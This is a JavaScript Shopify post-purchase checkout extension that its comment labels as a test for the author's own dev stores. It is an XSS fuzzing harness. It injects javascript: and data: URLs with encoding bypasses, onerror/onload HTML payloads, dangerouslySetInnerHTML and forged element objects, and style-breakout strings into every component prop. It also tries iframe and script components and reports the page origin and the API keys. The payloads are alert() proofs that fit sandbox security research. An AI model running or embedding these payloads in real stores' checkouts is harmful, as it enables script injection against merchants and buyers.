// Shopify post-purchase extension test, own dev stores only (intent 8368)
(function(){
 var J='javascript:alert(document.domain)';
 var V={https:'https://example.com/zqok',js:J,tab:'\tjava\nscript:alert(document.domain)',ctl:'\u0001'+J,slash:'javascript://example.com/%0aalert(document.domain)',data:'data:text/html,<script>alert(1)</scr'+'ipt>',blob:'blob:https://example.com/zq',vbs:'vbscript:zq',view:'view-source:'+J,rel:'/zqrel',arr:[J],obj:{href:J},chk:'shopify:checkout'+J};
 var H='<img src=zq onerror=alert(document.domain)><svg onload=alert(document.domain)>',X={__html:H};
 var EX={href:J,src:J,srcdoc:H,srcDoc:H,action:J,formAction:J,innerHTML:H,dangerouslySetInnerHTML:X,className:'zqcls',style:{color:'red'},onclick:'alert(1)'};
 shopify.extend('Checkout::PostPurchase::ShouldRender',function(a){ return {render:true}; });
 shopify.extend('Checkout::PostPurchase::Render',function(root,api){
  var n=0,errs=[];
  function add(t,p,k){ try{ root.appendChild(root.createComponent(t,Object.assign({},EX,p),k)); n++; }catch(e){ errs.push(t+': '+e.message); } }
  for(var k in V){ add('Link',{to:V[k],id:'zqL.'+k},'L '+k); add('Link',{to:V[k],id:'zqX.'+k,external:true},'X '+k); add('Button',{to:V[k]},'B '+k); if(k!=='arr'&&k!=='obj') add('Image',{source:V[k],description:H,sources:[{source:V[k],viewportSize:'small',resolution:1}]}); }
  add('Banner',{title:H,status:'info',collapsible:true},H); add('CalloutBanner',{title:H},H); add('Heading',{id:'zqh',level:1},H); add('Text',{role:{type:'abbreviation','for':H}},H); add('Text',{role:{type:'datetime',machineReadable:H}},H); add('TextBlock',{},H);
  add('Checkbox',{name:H,error:H,accessibilityLabel:H,value:true},H); add('Radio',{name:H,accessibilityLabel:H},H); add('Select',{label:H,placeholder:H,error:H,name:H,value:H,options:[{value:H,label:H}]}); add('TextField',{label:H,error:H,name:H,value:H,tooltip:{label:H,content:H}}); add('TextField',{label:'ml',multiline:true,value:'</textarea>'+H}); add('BuyerConsent',{policy:'subscriptions',error:H,checked:false});
  add('Layout',{maxInlineSize:'1;}</style>'+H,sizes:[0.5,'</style>'+H],media:[{viewportSize:'</style>'+H,sizes:['</style>'+H],maxInlineSize:'</style>'+H}]},'layout'); add('Tiles',{maxPerLine:'1;x:'+H,breakAt:H},'tiles'); add('Spinner',{},H); add('View',{},H); add('Form',{onSubmit:function(){}},H);
  add('Button',{onPress:function(){ [['html',X],['ctor',{constructor:undefined,type:'div',props:{dangerouslySetInnerHTML:X},key:null,ref:null,__v:1,__b:1}],['arr',[{constructor:undefined,type:'div',props:{dangerouslySetInnerHTML:X},key:null,ref:null}]]].forEach(function(a){ try{ root.appendChild(root.createComponent('Banner',{title:a[1]},'forged '+a[0])); }catch(e){} }); root.appendChild(root.createComponent('TextBlock',{},'zqforged')); }},'Forge');
  add('Button',{onPress:function(){ ['iframe','script','a','constructor'].forEach(function(t){ var s='zqname '+t+' '; try{ root.appendChild(root.createComponent(t,{src:J,href:J,srcdoc:H})); s+='accepted'; }catch(e){ s+=e.message; } root.appendChild(root.createComponent('TextBlock',{},s)); }); }},'Names');
  add('Button',{onPress:function(){ return api.calculateChangeset({changes:[]}).then(function(r){ root.appendChild(root.createComponent('TextBlock',{},'zqcalc '+JSON.stringify(r).slice(0,600))); }); }},'Calc');
  add('Button',{onPress:function(){ return api.done(); }},'Done');
  root.appendChild(root.createComponent('TextBlock',{},'zqdone n '+n+' errors '+errs.join(' ; ')+' origin '+self.location.origin+' api '+Object.keys(api).join(',')));
  root.mount();
 });
})();